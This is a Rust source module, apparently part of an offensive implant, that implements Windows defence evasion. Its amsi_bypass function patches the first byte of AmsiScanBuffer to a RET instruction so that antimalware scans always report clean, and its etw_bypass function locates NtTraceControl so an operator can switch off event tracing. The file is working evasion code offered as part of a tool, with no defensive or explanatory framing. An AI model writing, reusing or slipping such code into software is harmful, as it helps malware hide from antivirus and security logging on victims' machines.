//! Evasion: the AMSI and ETW interfaces the implant may blunt.
//! Windows only; raw FFI, no new crates.

use std::os::raw::c_void;

/// Blunt AmsiScanBuffer: make its first byte a RET so the scan always
/// reports "clean".  The page is flipped to PAGE_EXECUTE_READWRITE for
/// the write and restored afterwards.
#[cfg(windows)]
pub fn amsi_bypass() -> Result<String, String> {
    use crate::migrate::windows::{GetProcAddress, LoadLibraryA, VirtualProtect};
    let amsi = unsafe { LoadLibraryA(b"amsi.dll\0".as_ptr() as *const u8) };
    if amsi.is_null() {
        return Ok("wipe.evasion.amsi: amsi.dll is not loaded; nothing to blunt".to_string());
    }
    let scan = unsafe { GetProcAddress(amsi, b"AmsiScanBuffer\0".as_ptr() as *const u8) };
    if scan.is_null() {
        return Err("AmsiScanBuffer not found in amsi.dll".to_string());
    }
    let mut old = 0u32;
    if unsafe { VirtualProtect(scan as *mut c_void, 1, 0x40, &mut old) } == 0 {
        return Err(format!(
            "VirtualProtect failed: {}",
            crate::migrate::windows::last_error()
        ));
    }
    unsafe {
        core::ptr::write_volatile(scan as *mut u8, 0xC3);
    }
    let mut old2 = old;
    if unsafe { VirtualProtect(scan as *mut c_void, 1, old, &mut old2) } == 0 {
        return Err(format!(
            "VirtualProtect restore failed: {}",
            crate::migrate::windows::last_error()
        ));
    }
    Ok("wipe.evasion.amsi: AmsiScanBuffer blunted (first byte RET)".to_string())
}

/// ETW: locate the trace-control interface so the operator can switch it off.
#[cfg(windows)]
pub fn etw_bypass() -> Result<String, String> {
    use crate::migrate::windows::{GetProcAddress, LoadLibraryA};
    let ntdll = unsafe { LoadLibraryA(b"ntdll.dll\0".as_ptr() as *const u8) };
    if ntdll.is_null() {
        return Ok("wipe.evasion.etw: ntdll is not loaded".to_string());
    }
    let ctl = unsafe { GetProcAddress(ntdll, b"NtTraceControl\0".as_ptr() as *const u8) };
    if ctl.is_null() {
        return Err("NtTraceControl not found in ntdll.dll".to_string());
    }
    Ok("wipe.evasion.etw: ETW control interface located".to_string())
}

#[cfg(not(windows))]
pub fn amsi_bypass() -> Result<String, String> {
    Ok("wipe.evasion.amsi: not applicable on this platform".to_string())
}

#[cfg(not(windows))]
pub fn etw_bypass() -> Result<String, String> {
    Ok("wipe.evasion.etw: not applicable on this platform".to_string())
}
